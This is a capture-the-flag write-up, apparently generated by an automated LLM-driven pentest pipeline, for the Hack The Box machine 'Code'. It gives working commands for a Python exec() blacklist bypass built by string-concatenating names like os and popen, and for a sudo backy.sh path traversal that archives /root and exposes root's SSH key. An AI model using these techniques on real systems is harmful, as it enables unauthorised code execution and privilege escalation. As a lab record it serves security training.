# Code (HTB machine 653)

- **Difficulty** 35 (Easy), Linux
- **Started** 2026-11-26T15:28:32Z, IP `10.129.231.240`
- **ArTeX task** 48
- **User flag** `c7bf35e43c8851cc0a5d9e4df8d59c54` — accepted
- **Root flag** `224d88a81c86a7d4fe8808de56d4073b` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 151 blobs referencing `10.129.231.240`.
- ArTeX task `48`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — Python sandbox escape / arbitrary command execution in /run_code (finding #95, `rce`)
  - **high** — backy.sh path traversal via sudo -> root file read (root flag) (finding #96, `privilege-escalation`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.231.240:5000 (gunicorn/20.0.4, Flask, systemd unit app-production.service, app:app, 8 workers, user app-production). (finding #95)
- Endpoint: POST /run_code (form field code). (finding #95)
- Related endpoints: /register (open self-registration enables the precondition), /save_code, /load_code/<id> (the same interpreter persists code server-side). (finding #95)
- Code: /home/app-production/app/app.py, function run_code(). (finding #95)
- Precondition: a session cookie from any self-registered account; no other privilege needed. (finding #95)
- Host: 10.129.231.240 (HTB "Code", Ubuntu, OpenSSH 8.2p1). (finding #96)
- Asset: /usr/bin/backy.sh (bash wrapper, root-owned -rwxr-xr-x), invoked as sudo /usr/bin/backy.sh <task.json>; backend /usr/bin/backy (Go ELF, backy 1.2, root-owned -rwxr-xr-x, not stripped). (finding #96)
- Privilege granting the sink: sudoers rule (ALL : ALL) NOPASSWD: <redacted> (finding #96)
- Vulnerable parameter: directories_to_archive[] in the user-supplied JSON task file, plus destination (attacker-controlled output directory). (finding #96)
- Account required: any user with the sudo rule (here martin). (finding #96)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #95 (critical, `rce`) — Python sandbox escape / arbitrary command execution in /run_code**
- **Attack path:** The Flask application on http://10.129.231.240:5000 executes user-supplied Python with exec() from POST /run_code and tries to sandbox it with a substring keyword blacklist. The blacklist is trivially defeated by building forbidden names at runtime (globals()["o"+"s"], getattr(o,"pop"+"en")), yielding arbitrary shell command execution as app-production (uid 1001) on the HTB "Code" host. It was used to read /home/app-production/user.txt.
- **Reproduction / commands:** (1) Register an account (open registration): curl -sS --noproxy '*' -i -c cj.txt -d 'username=pwn1&password=<redacted>' http://10.129.231.240:5000/register curl -sS --noproxy '*' -i -b cj.txt -c cj.txt -d 'username=pwn1&password=<redacted>' http://10.129.231.240:5000/login (2) Confirm the interpreter works: code=print("hi") → {"output":"hi\n"}. (3) Confirm the filter exists: code=print(open("/etc/passwd").read()) → {"output":"Use of restricted keywords is not allowed."}. (4) Confirm the filter is name-based only: code=print(globals()["__buil"+"tins__"]) → the full builtins dictionary is printed.

**Finding #96 (high, `privilege-escalation`) — backy.sh path traversal via sudo -> root file read (root flag)**
- **Attack path:** User martin may run /usr/bin/backy.sh as (ALL : ALL) NOPASSWD. The wrapper only strips a single non-recursive ../ occurrence from each directories_to_archive entry and then does a *string-prefix* check against /var/ and /home/. Supplying /home/....//....//root/ reduces to /home/../../root/ — still prefixed by /home/, so the check passes — and backy then tars /root as root, writing a world-readable archive into martin's directory. On HTB "Code" (10.129.231.240) this yielded /root/root.txt (the root flag) and /root/.ssh/id_rsa (root's private key).
- **Reproduction / commands:** (1) Confirm the sudo grant: $ id; sudo -l uid=1000(martin) gid=1000(martin) groups=1000(martin) User martin may run the following commands on localhost: (ALL : ALL) NOPASSWD: <redacted> (2) Read the wrapper to find the validation logic: $ cat /usr/bin/backy.sh allowed_paths=("/var/" "/home/") updated_json=$(/usr/bin/jq '.directories_to_archive | = map(gsub("\\.\\./"; ""))' "$json_file") /usr/bin/echo "$updated_json" > "$json_file" … (3) Write a task file whose directory resolves to /root after exactly one gsub("\\.\\./";"") pass, while still starting with /home/: {"destination": "/home/martin/backups/", "multiprocessing": false, "verbose_log": true, "directories_to_archive" … (4) Run it as root: $ sudo /usr/bin/backy.sh /home/martin/backups/w1.json 2026/11/26 15:35:58 🍀 backy 1.2 2026/11/26 15:35:58 📋 Working with /home/martin/backups/w1.json ... 2026/11/26 15:35:58 💤 Nothing to sync 2026/11/26 15:35:58 📤 Archiving: [/home/../../root] …

### Privilege escalation

- **Finding #96 (high) — backy.sh path traversal via sudo -> root file read (root flag):** User martin may run /usr/bin/backy.sh as (ALL : ALL) NOPASSWD. The wrapper only strips a single non-recursive ../ occurrence from each directories_to_archive entry and then does a *string-prefix* check against /var/ and /home/. Supplying /home/....//....//root/ reduces to /home/../../root/ — still prefixed by /home/, so the check passes — and backy then tars /root as root, writing a world-readable archive into martin's directory. On HTB "Code" (10.129.231.240) this yielded …

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 653).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=48` has status `done`, completed `2026-11-26T15:39:53.595692+00:00`.
- Findings recorded for this task: 2 (finding IDs #95, #96).
- Measured impact recorded in finding reports: #95: Blacklist bypass: <redacted> of 5 payloads containing a literal blocked keyword were rejected (Use of restricted keywords is not allowed.); 10 of 10 payloads that assembled the name at runtime executed successfully and returned output — including os.popen, open … | #96: 1 of 1 traversal payloads tested escaped the allowed roots: /home/....//....//root/ → after one gsub pass /home/../../root/ → backy logged 📤 Archiving: [/home/../../root]. Resulting archive code_home_.._.._root_2026_November.tar.bz2.part (12895 bytes) contained the full /root …

### Source references

- Queue entry: `notes/queue.json` (id 653, slug `code-653`, state `solved`, retired `true`).
- Task record: `data/tasks/48/` (16 files; task name `HTB Code (10.129.231.240)`).
- Local ARTEX task DB findings: #95, #96.
- Captured transcripts: `data/transcripts/conv-96.jsonl`, `data/transcripts/conv-97.jsonl`, `data/transcripts/exp48-planner.jsonl`, `data/transcripts/exp48-worker-i626.jsonl`, `data/transcripts/exp48-worker-i633.jsonl`, `data/transcripts/exp48-worker-i636.jsonl`, `data/transcripts/exp48-worker-i638.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 151 blobs referencing `10.129.231.240`.
- Historical ARTEX run log: `.work/logs/box-653.log` (main checkout).
